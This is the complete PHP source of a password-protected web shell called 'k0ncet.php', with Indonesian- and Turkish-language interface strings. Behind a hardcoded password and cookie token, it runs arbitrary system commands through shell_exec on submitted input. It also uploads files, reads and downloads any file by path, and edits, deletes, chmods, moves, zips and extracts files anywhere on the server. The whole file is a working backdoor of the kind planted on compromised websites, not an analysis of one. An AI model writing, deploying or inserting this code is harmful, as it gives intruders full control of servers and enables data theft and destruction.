<?php
@set_time_limit(0);

define('K0NCET_PASS', 'k0ncet123');
define('K0NCET_COOKIE', 'k0ncet_ok');
define('K0NCET_TOKEN', '4d648921b9f347ef00fd5f122f3da00cc36ea7edac884af1e9edc41cb21b0907');

function k0ncet_https()
{
    return (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off')
        || (isset($_SERVER['SERVER_PORT']) && (int) $_SERVER['SERVER_PORT'] === 443);
}

function k0ncet_authed()
{
    return !empty($_COOKIE[K0NCET_COOKIE])
        && hash_equals(K0NCET_TOKEN, (string) $_COOKIE[K0NCET_COOKIE]);
}

function k0ncet_set_auth()
{
    setcookie(K0NCET_COOKIE, K0NCET_TOKEN, time() + 604800, '/', '', k0ncet_https(), true);
    $_COOKIE[K0NCET_COOKIE] = K0NCET_TOKEN;
}

function k0ncet_clear_auth()
{
    setcookie(K0NCET_COOKIE, '', time() - 3600, '/', '', k0ncet_https(), true);
    unset($_COOKIE[K0NCET_COOKIE]);
}

if (isset($_GET['logout'])) {
    k0ncet_clear_auth();
    $self = isset($_SERVER['REQUEST_URI']) ? strtok($_SERVER['REQUEST_URI'], '?') : 'k0ncet.php';
    header('Location: ' . $self);
    exit;
}

$login_err = false;
$authed = k0ncet_authed();

if (!$authed && $_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['pass'])) {
    if (trim($_POST['pass']) === K0NCET_PASS) {
        k0ncet_set_auth();
        $authed = true;
    } else {
        $login_err = true;
    }
}

if (!$authed) {
    echo '<!DOCTYPE HTML><HTML><HEAD><title>k0ncet.php</title><style>
body{font-family:monospace;font-weight:bold;font-size:18px;background:#c5c5c5;color:#000;margin:0;padding:40px}
.box{max-width:420px;margin:80px auto;padding:24px;border:3px solid #000;background:#ddd}
input{font-size:18px;font-weight:bold;padding:8px;border:1px solid #000;border-radius:5px;width:100%;box-sizing:border-box;margin:8px 0}
button{font-size:18px;font-weight:bold;padding:8px 16px;border:1px solid #000;border-radius:5px;cursor:pointer}
.err{color:red;margin-bottom:8px}
</style></HEAD><BODY><div class="box"><h2>k0ncet.php login</h2>';
    if ($login_err) {
        echo '<p class="err">Sifre yanlis.</p>';
    }
    echo '<form method="POST" action=""><label>Password</label>
<input type="password" name="pass" autofocus required>
<button type="submit">Login</button></form></div></BODY></HTML>';
    exit;
}

/* ===== FUNGSI TAMBAHAN ===== */
function copy_dir($src, $dst){
    if(!is_dir($src)) return false;
    if(!is_dir($dst)) mkdir($dst, 0755, true);
    $files = scandir($src);
    foreach($files as $file){
        if($file == '.' || $file == '..') continue;
        $s = $src.'/'.$file;
        $d = $dst.'/'.$file;
        if(is_dir($s)){
            copy_dir($s, $d);
        }else{
            copy($s, $d);
        }
    }
    return true;
}

function del_dir($dir){
    if(!is_dir($dir)) return false;
    $files = scandir($dir);
    foreach($files as $file){
        if($file == '.' || $file == '..') continue;
        $p = $dir.'/'.$file;
        if(is_dir($p)) del_dir($p);
        else unlink($p);
    }
    return rmdir($dir);
}

function zip_dir($src, $zipFile){
    $zip = new ZipArchive();
    if($zip->open($zipFile, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) return false;
    $src = rtrim($src, '/');
    $files = new RecursiveIteratorIterator(
        new RecursiveDirectoryIterator($src, RecursiveDirectoryIterator::SKIP_DOTS),
        RecursiveIteratorIterator::LEAVES_ONLY
    );
    foreach($files as $file){
        if(!$file->isDir()){
            $filePath = $file->getRealPath();
            $relativePath = substr($filePath, strlen($src) + 1);
            $zip->addFile($filePath, $relativePath);
        }
    }
    return $zip->close();
}

function human_size($bytes){
    if($bytes >= 1073741824) return round($bytes/1073741824, 2).' GB';
    if($bytes >= 1048576) return round($bytes/1048576, 2).' MB';
    if($bytes >= 1024) return round($bytes/1024, 2).' KB';
    return $bytes.' B';
}

function sort_link($col, $path, $sort, $dir){
    $newdir = ($sort == $col && $dir == 'asc') ? 'desc' : 'asc';
    return '?path='.urlencode($path).'&sort='.$col.'&dir='.$newdir;
}

/* ===== PROSES BULK ACTION ===== */
$bulk_msg = '';
if(isset($_POST['bulk_action']) && $_POST['bulk_action'] !== '' && !empty($_POST['selected'])){
    $action = $_POST['bulk_action'];
    $selected = $_POST['selected'];
    $ok = 0; $fail = 0;
    foreach($selected as $sel){
        $sel = str_replace('\\', '/', $sel);
        if($action == 'delete'){
            if(is_dir($sel)){ if(del_dir($sel)) $ok++; else $fail++; }
            else { if(unlink($sel)) $ok++; else $fail++; }
        }elseif($action == 'chmod' && isset($_POST['bulk_perm'])){
            if(chmod($sel, $_POST['bulk_perm'])) $ok++; else $fail++;
        }elseif($action == 'copy' && isset($_POST['bulk_dest'])){
            $dest = rtrim($_POST['bulk_dest'], '/').'/'.basename($sel);
            if(is_dir($sel)){ if(copy_dir($sel, $dest)) $ok++; else $fail++; }
            else { if(copy($sel, $dest)) $ok++; else $fail++; }
        }elseif($action == 'move' && isset($_POST['bulk_dest'])){
            $dest = rtrim($_POST['bulk_dest'], '/').'/'.basename($sel);
            if(rename($sel, $dest)) $ok++; else $fail++;
        }elseif($action == 'zip'){
            $zipName = $path.'/'.basename($sel).'.zip';
            if(is_dir($sel)){ if(zip_dir($sel, $zipName)) $ok++; else $fail++; }
            else {
                $zip = new ZipArchive();
                if($zip->open($zipName, ZipArchive::CREATE | ZipArchive::OVERWRITE) === true){
                    $zip->addFile($sel, basename($sel));
                    $zip->close(); $ok++;
                } else $fail++;
            }
        }
    }
    $bulk_msg = '<font color="green">Bulk '.htmlspecialchars($action).': '.$ok.' berhasil, '.$fail.' gagal.</font>';
}

echo '<!DOCTYPE HTML>
<HTML>
<HEAD>
<title>k0ncet.php</title>
<style>
body{
font-family: monospace;
font-weight: bold;
font-size: 18px;
background-color: #c5c5c5;
color: #000;
}
#content tr:hover{
background-color: #ccc;
}
#content .first{
background-color: #ccc;
}
#content .first:hover{
background-color: #ccc;
}
table{
border: 3px #000 solid;
}
a{
color: #000;
text-decoration: none;
}
a:hover{
color: #00f;
}
input,select,textarea{
border: 1px #000 solid;
-moz-border-radius: 5px;
-webkit-border-radius:5px;
border-radius:5px;
}
input {
 font-size: 18px;
 font-weight: bold;
 padding: 5px;
}
select {
font-size: 19px
}
textarea {
font-size: 10px
}
td, tr { padding: 2px 5px; }
.toolbar {
max-width: 920px;
margin: 10px auto;
padding: 10px;
border: 2px solid #000;
background: #ddd;
}
.toolbar form { display: inline-block; margin: 4px; }
.info-box {
max-width: 920px;
margin: 10px auto;
padding: 10px;
border: 2px solid #000;
background: #eee;
font-size: 15px;
}
</style>
</HEAD>
<BODY>
<hr width="920" color="black"/>
<hr width="920" color="black"/><center><p><h2>Your IP : ' .$_SERVER["REMOTE_ADDR"]. '</h2></p></center>
<hr width="920" color="black"/>

<div class="info-box">
<b>Server Info:</b> PHP '.phpversion().' | OS: '.php_uname('s').' '.php_uname('r').' | Free Disk: '.human_size(disk_free_space($path ?? getcwd())).' | Total Disk: '.human_size(disk_total_space($path ?? getcwd())).'
</div>';

/* ===== PATH & BREADCRUMB ===== */
if(isset($_GET['path'])){
    $path = $_GET['path'];
}else{
    $path = getcwd();
}
$path = str_replace('\\','/',$path);
$path = rtrim($path, '/');
if($path == '') $path = '/';
$paths = explode('/',$path);

echo '<table width="920" border="1px" cellpadding="7" cellspacing="0" align="center">
<tr><td style="padding: 8px">Current Path : ';
foreach($paths as $id=>$pat){
    if($pat == '' && $id == 0){
        echo '<a href="?path=/">/</a>';
        continue;
    }
    if($pat == '') continue;
    echo '<a href="?path=';
    for($i=0;$i<=$id;$i++){
        echo "$paths[$i]";
        if($i != $id) echo "/";
    }
    echo '">'.$pat.'</a>/';
}
echo '</td></tr>';

/* ===== UPLOAD MULTIPLE ===== */
if(isset($_FILES['file']) && is_array($_FILES['file']['name'])){
    $count = count($_FILES['file']['name']);
    $ok = 0; $fail = 0;
    for($i=0; $i<$count; $i++){
        if($_FILES['file']['error'][$i] === UPLOAD_ERR_OK){
            if(copy($_FILES['file']['tmp_name'][$i], $path.'/'.$_FILES['file']['name'][$i])) $ok++;
            else $fail++;
        }
    }
    echo '<tr><td style="padding:8px"><font color="green">Upload: '.$ok.' berhasil, '.$fail.' gagal.</font></td></tr>';
}
echo '<tr><td style="padding:8px">
<form enctype="multipart/form-data" method="POST">
Upload File(s) : <input type="file" name="file[]" multiple />
<input type="submit" value="Upload" />
</form>
</td></tr>';

/* ===== MAKE DIR ===== */
if(isset($_POST['mkdir']) && $_POST['mkdir'] !== ''){
    $newdir = $path.'/'.trim($_POST['mkdir']);
    if(!file_exists($newdir)){
        if(mkdir($newdir, 0755, true)){
            echo '<tr><td style="padding:8px"><font color="green">Make Dir Berhasil: '.htmlspecialchars($_POST['mkdir']).'</font></td></tr>';
        }else{
            echo '<tr><td style="padding:8px"><font color="red">Make Dir Gagal..</font></td></tr>';
        }
    }else{
        echo '<tr><td style="padding:8px"><font color="red">Directory sudah ada..</font></td></tr>';
    }
}
echo '<tr><td style="padding:8px">
<form method="POST" style="display:inline">
Make Dir : <input type="text" name="mkdir" placeholder="folder_baru" required />
<input type="submit" value="Buat" />
</form>
</td></tr>';

/* ===== SHELL COMMAND ===== */
if(isset($_POST['cmd']) && $_POST['cmd'] !== ''){
    echo '<tr><td style="padding:8px"><b>Command:</b> '.htmlspecialchars($_POST['cmd']).'<br /><pre>';
    $output = shell_exec($_POST['cmd'].' 2>&1');
    echo htmlspecialchars($output);
    echo '</pre></td></tr>';
}
echo '<tr><td style="padding:8px">
<form method="POST" style="display:inline">
Shell : <input type="text" name="cmd" placeholder="ls -la" size="40" />
<input type="submit" value="Exec" />
</form>
</td></tr>';

/* ===== SEARCH ===== */
$search = isset($_GET['search']) ? trim($_GET['search']) : '';
echo '<tr><td style="padding:8px">
<form method="GET" style="display:inline">
<input type="hidden" name="path" value="'.htmlspecialchars($path).'">
Search : <input type="text" name="search" value="'.htmlspecialchars($search).'" placeholder="nama file/folder" />
<input type="submit" value="Cari" />
</form>
</td></tr>';

/* ===== SORT ===== */
$sort = isset($_GET['sort']) ? $_GET['sort'] : 'name';
$dir = isset($_GET['dir']) && $_GET['dir'] == 'desc' ? 'desc' : 'asc';

/* ===== BULK MESSAGE ===== */
if($bulk_msg) echo '<tr><td style="padding:8px">'.$bulk_msg.'</td></tr>';

echo '</table>';

/* ===== FILE VIEW ===== */
if(isset($_GET['filesrc'])){
    echo "<br /><center><b>Current File : </b>".htmlspecialchars($_GET['filesrc'])."</center><br />";
    echo '<div style="max-width:920px;margin:0 auto"><pre>'.htmlspecialchars(file_get_contents($_GET['filesrc'])).'</pre></div>';
    echo '<center><a href="?path='.urlencode($path).'">[ Kembali ]</a></center>';
    echo '<hr width="920" color="black"/>';
    echo '<center><a href="?logout=1">Logout</a></center></BODY></HTML>';
    exit;
}

/* ===== DOWNLOAD ===== */
if(isset($_GET['download'])){
    $file = $_GET['download'];
    if(is_file($file)){
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="'.basename($file).'"');
        header('Content-Length: '.filesize($file));
        readfile($file);
        exit;
    }
}

/* ===== OPTION HANDLER (single) ===== */
if(isset($_GET['option']) && isset($_POST['opt']) && $_POST['opt'] != '' && $_POST['opt'] != 'delete' && $_POST['opt'] != 'bulk'){
    echo '<br /><center>'.htmlspecialchars($_POST['path']).'<br /><br />';
    if($_POST['opt'] == 'chmod'){
        if(isset($_POST['perm'])){
            if(chmod($_POST['path'],$_POST['perm'])){
                echo '<font color="green">Chmod Success..</font><br />';
            }else{
                echo '<font color="red">Chmod Gagal..</font><br />';
            }
        }
        echo '<form method="POST">
Permission : <input name="perm" type="text" size="4" value="'.substr(sprintf('%o', fileperms($_POST['path'])), -4).'" />
<input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
<input type="hidden" name="opt" value="chmod">
<input type="submit" value="Save" />
</form>';
    }elseif($_POST['opt'] == 'rename'){
        if(isset($_POST['newname'])){
            if(rename($_POST['path'],$path.'/'.$_POST['newname'])){
                echo '<font color="green">Rename Berhasil..</font><br />';
            }else{
                echo '<font color="red">Rename Gagal..</font><br />';
            }
            $_POST['name'] = $_POST['newname'];
        }
        echo '<form method="POST">
New Name : <input name="newname" type="text" size="20" value="'.htmlspecialchars($_POST['name']).'" />
<input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
<input type="hidden" name="opt" value="rename">
<input type="submit" value="Save" />
</form>';
    }elseif($_POST['opt'] == 'edit'){
        if(isset($_POST['src'])){
            $fp = fopen($_POST['path'],'w');
            if(fwrite($fp,$_POST['src'])){
                echo '<font color="green">Edit File Berhasil..</font><br />';
            }else{
                echo '<font color="red">Edit File Gagal..</font><br />';
            }
            fclose($fp);
        }
        echo '<form method="POST">
<textarea cols=130 rows=10 name="src">'.htmlspecialchars(file_get_contents($_POST['path'])).'</textarea><br />
<input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
<input type="hidden" name="opt" value="edit">
<input type="submit" value="Save" />
</form>';
    }elseif($_POST['opt'] == 'copy'){
        if(isset($_POST['dest'])){
            $dest = $_POST['dest'];
            if(is_dir($_POST['path'])){
                if(copy_dir($_POST['path'], $dest)) echo '<font color="green">Copy Dir Berhasil..</font><br />';
                else echo '<font color="red">Copy Dir Gagal..</font><br />';
            }else{
                if(copy($_POST['path'], $dest)) echo '<font color="green">Copy File Berhasil..</font><br />';
                else echo '<font color="red">Copy File Gagal..</font><br />';
            }
        }
        echo '<form method="POST">
Destination Path : <input name="dest" type="text" size="40" value="'.htmlspecialchars($_POST['path']).'" />
<input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
<input type="hidden" name="opt" value="copy">
<input type="submit" value="Copy" />
</form>';
    }elseif($_POST['opt'] == 'move'){
        if(isset($_POST['dest'])){
            if(rename($_POST['path'], $_POST['dest'])) echo '<font color="green">Move Berhasil..</font><br />';
            else echo '<font color="red">Move Gagal..</font><br />';
        }
        echo '<form method="POST">
Destination Path : <input name="dest" type="text" size="40" value="'.htmlspecialchars($_POST['path']).'" />
<input type="hidden" name="path" value="'.htmlspecialchars($_POST['path']).'">
<input type="hidden" name="opt" value="move">
<input type="submit" value="Move" />
</form>';
    }elseif($_POST['opt'] == 'zip'){
        $zipName = $path.'/'.basename($_POST['path']).'.zip';
        if(is_dir($_POST['path'])){
            if(zip_dir($_POST['path'], $zipName)) echo '<font color="green">Zip Dir Berhasil..</font><br />';
            else echo '<font color="red">Zip Dir Gagal..</font><br />';
        }else{
            $zip = new ZipArchive();
            if($zip->open($zipName, ZipArchive::CREATE | ZipArchive::OVERWRITE) === true){
                $zip->addFile($_POST['path'], basename($_POST['path']));
                $zip->close();
                echo '<font color="green">Zip File Berhasil..</font><br />';
            }else echo '<font color="red">Zip File Gagal..</font><br />';
        }
    }elseif($_POST['opt'] == 'extract'){
        $zip = new ZipArchive();
        if($zip->open($_POST['path']) === true){
            $zip->extractTo($path);
            $zip->close();
            echo '<font color="green">Extract Berhasil..</font><br />';
        }else{
            echo '<font color="red">Extract Gagal..</font><br />';
        }
    }
    echo '<br /><a href="?path='.urlencode($path).'">[ Kembali ]</a></center>';
    echo '<hr width="920" color="black"/>';
    echo '<center><a href="?logout=1">Logout</a></center></BODY></HTML>';
    exit;
}

/* ===== DELETE SINGLE ===== */
if(isset($_GET['option']) && isset($_POST['opt']) && $_POST['opt'] == 'delete'){
    if($_POST['type'] == 'dir'){
        if(del_dir($_POST['path'])) echo '<center><font color="green">Delete Directory Berhasil..</font></center><br />';
        else echo '<center><font color="red">Delete Directory Gagal..</font></center><br />';
    }elseif($_POST['type'] == 'file'){
        if(unlink($_POST['path'])) echo '<center><font color="green">Delete File Berhasil..</font></center><br />';
        else echo '<center><font color="red">Delete File Gagal..</font></center><br />';
    }
}

/* ===== SCANDIR & FILTER ===== */
$scandir = scandir($path);
$dirs = array();
$files = array();
foreach($scandir as $item){
    if($item == '.' || $item == '..') continue;
    $full = $path.'/'.$item;
    if($search !== '' && stripos($item, $search) === false) continue;
    if(is_dir($full)){
        $dirs[] = $item;
    }else{
        $files[] = $item;
    }
}

/* ===== SORT FUNCTION ===== */
function cmp_items($a, $b, $path, $sort, $dir){
    $fa = $path.'/'.$a;
    $fb = $path.'/'.$b;
    if($sort == 'size'){
        $va = is_dir($fa) ? -1 : filesize($fa);
        $vb = is_dir($fb) ? -1 : filesize($fb);
    }elseif($sort == 'date'){
        $va = filemtime($fa);
        $vb = filemtime($fb);
    }elseif($sort == 'perm'){
        $va = fileperms($fa);
        $vb = fileperms($fb);
    }else{
        $va = strtolower($a);
        $vb = strtolower($b);
    }
    $r = ($va < $vb) ? -1 : (($va > $vb) ? 1 : 0);
    return $dir == 'desc' ? -$r : $r;
}
usort($dirs, function($a,$b) use ($path,$sort,$dir){ return cmp_items($a,$b,$path,$sort,$dir); });
usort($files, function($a,$b) use ($path,$sort,$dir){ return cmp_items($a,$b,$path,$sort,$dir); });

/* ===== BULK FORM ===== */
echo '<div class="toolbar">
<form method="POST" id="bulkForm">
<input type="hidden" name="bulk_action" id="bulk_action" value="" />
<select id="bulkSelect" onchange="setBulk()">
<option value="">-- Bulk Action --</option>
<option value="delete">Delete Selected</option>
<option value="chmod">Chmod Selected</option>
<option value="copy">Copy Selected</option>
<option value="move">Move Selected</option>
<option value="zip">Zip Selected</option>
</select>
<input type="text" id="bulkExtra" placeholder="perm / dest path" style="display:none" />
<button type="button" onclick="submitBulk()">Apply</button>
</form>
<script>
function setBulk(){
    var v = document.getElementById("bulkSelect").value;
    var e = document.getElementById("bulkExtra");
    if(v=="chmod"){ e.style.display="inline"; e.placeholder="mis. 0644"; e.name="bulk_perm"; }
    else if(v=="copy"||v=="move"){ e.style.display="inline"; e.placeholder="dest path"; e.name="bulk_dest"; }
    else { e.style.display="none"; e.name=""; }
}
function submitBulk(){
    var v = document.getElementById("bulkSelect").value;
    if(v==""){ alert("Pilih aksi bulk"); return; }
    var checked = document.querySelectorAll("input[name=\'selected[]\']:checked");
    if(checked.length == 0){ alert("Pilih minimal 1 item"); return; }
    document.getElementById("bulk_action").value = v;
    document.getElementById("bulkForm").submit();
}
</script>
</div>';

/* ===== TABLE ===== */
echo '<div id="content"><table width="920" border="1.5px" cellpadding="5" cellspacing="0" align="center">
<tr class="first">
<td><center><input type="checkbox" onclick="toggleAll(this)" /></center></td>
<td><center><a href="'.sort_link('name',$path,$sort,$dir).'">Name</a></center></td>
<td><center><a href="'.sort_link('size',$path,$sort,$dir).'">Size</a></center></td>
<td><center><a href="'.sort_link('date',$path,$sort,$dir).'">Date Modified</a></center></td>
<td><center><a href="'.sort_link('perm',$path,$sort,$dir).'">Permissions</a></center></td>
<td><center>Options</center></td>
</tr>
<script>
function toggleAll(cb){
    var cbs = document.querySelectorAll("input[name=\'selected[]\']");
    for(var i=0;i<cbs.length;i++) cbs[i].checked = cb.checked;
}
</script>';

/* ===== LIST DIRS ===== */
foreach($dirs as $dirName){
    $full = $path.'/'.$dirName;
    $mtime = filemtime($full);
    $dateStr = date('d-m-Y H:i', $mtime);
    echo "<tr>
<td><center><input type=\"checkbox\" name=\"selected[]\" value=\"".htmlspecialchars($full)."\" form=\"bulkForm\" /></center></td>
<td><a href=\"?path=".htmlspecialchars($full)."\">".htmlspecialchars($dirName)."/</a></td>
<td><center>--</center></td>
<td><center>".$dateStr."</center></td>
<td><center>";
    if(is_writable($full)) echo '<font color="Blue">';
    elseif(!is_readable($full)) echo '<font color="red">';
    echo perms($full);
    if(is_writable($full) || !is_readable($full)) echo '</font>';
    echo "</center></td>
<td><center><form method=\"POST\" action=\"?option&path=".urlencode($path)."\">
<select name=\"opt\">
<option value=\"\"></option>
<option value=\"delete\">Delete</option>
<option value=\"chmod\">Chmod</option>
<option value=\"rename\">Rename</option>
<option value=\"copy\">Copy</option>
<option value=\"move\">Move</option>
<option value=\"zip\">Zip</option>
</select>
<input type=\"hidden\" name=\"type\" value=\"dir\">
<input type=\"hidden\" name=\"name\" value=\"".htmlspecialchars($dirName)."\">
<input type=\"hidden\" name=\"path\" value=\"".htmlspecialchars($full)."\">
<input type=\"submit\" value=\"Oke\" />
</form></center></td>
</tr>";
}

echo '<tr class="first"><td></td><td></td><td></td><td></td><td></td><td></td></tr>';

/* ===== LIST FILES ===== */
foreach($files as $fileName){
    $full = $path.'/'.$fileName;
    $size = human_size(filesize($full));
    $mtime = filemtime($full);
    $dateStr = date('d-m-Y H:i', $mtime);
    $isZip = (strtolower(pathinfo($fileName, PATHINFO_EXTENSION)) == 'zip');
    echo "<tr>
<td><center><input type=\"checkbox\" name=\"selected[]\" value=\"".htmlspecialchars($full)."\" form=\"bulkForm\" /></center></td>
<td><a href=\"?filesrc=".urlencode($full)."&path=".urlencode($path)."\">".htmlspecialchars($fileName)."</a>
&nbsp;<a href=\"?download=".urlencode($full)."\" title=\"Download\">[DL]</a></td>
<td><center>".$size."</center></td>
<td><center>".$dateStr."</center></td>
<td><center>";
    if(is_writable($full)) echo '<font color="Blue">';
    elseif(!is_readable($full)) echo '<font color="red">';
    echo perms($full);
    if(is_writable($full) || !is_readable($full)) echo '</font>';
    echo "</center></td>
<td><center><form method=\"POST\" action=\"?option&path=".urlencode($path)."\">
<select name=\"opt\">
<option value=\"\"></option>
<option value=\"delete\">Delete</option>
<option value=\"chmod\">Chmod</option>
<option value=\"rename\">Rename</option>
<option value=\"edit\">Edit</option>
<option value=\"copy\">Copy</option>
<option value=\"move\">Move</option>
<option value=\"zip\">Zip</option>";
    if($isZip) echo "<option value=\"extract\">Extract</option>";
    echo "</select>
<input type=\"hidden\" name=\"type\" value=\"file\">
<input type=\"hidden\" name=\"name\" value=\"".htmlspecialchars($fileName)."\">
<input type=\"hidden\" name=\"path\" value=\"".htmlspecialchars($full)."\">
<input type=\"submit\" value=\"Oke\" />
</form></center></td>
</tr>";
}
echo '</table></div>';

echo '<center><a href="?logout=1">Logout</a><hr width="920" color="black"/> <center>
</BODY>
</HTML>';

function perms($file){
    $perms = fileperms($file);

    if (($perms & 0xC000) == 0xC000) {
        $info = 's';
    } elseif (($perms & 0xA000) == 0xA000) {
        $info = 'l';
    } elseif (($perms & 0x8000) == 0x8000) {
        $info = '-';
    } elseif (($perms & 0x6000) == 0x6000) {
        $info = 'b';
    } elseif (($perms & 0x4000) == 0x4000) {
        $info = 'd';
    } elseif (($perms & 0x2000) == 0x2000) {
        $info = 'c';
    } elseif (($perms & 0x1000) == 0x1000) {
        $info = 'p';
    } else {
        $info = 'u';
    }

    $info .= (($perms & 0x0100) ? 'r' : '-');
    $info .= (($perms & 0x0080) ? 'w' : '-');
    $info .= (($perms & 0x0040) ?
        (($perms & 0x0800) ? 's' : 'x' ) :
        (($perms & 0x0800) ? 'S' : '-'));

    $info .= (($perms & 0x0020) ? 'r' : '-');
    $info .= (($perms & 0x0010) ? 'w' : '-');
    $info .= (($perms & 0x0008) ?
        (($perms & 0x0400) ? 's' : 'x' ) :
        (($perms & 0x0400) ? 'S' : '-'));

    $info .= (($perms & 0x0004) ? 'r' : '-');
    $info .= (($perms & 0x0002) ? 'w' : '-');
    $info .= (($perms & 0x0001) ?
        (($perms & 0x0200) ? 't' : 'x' ) :
        (($perms & 0x0200) ? 'T' : '-'));

    return $info;
}
?>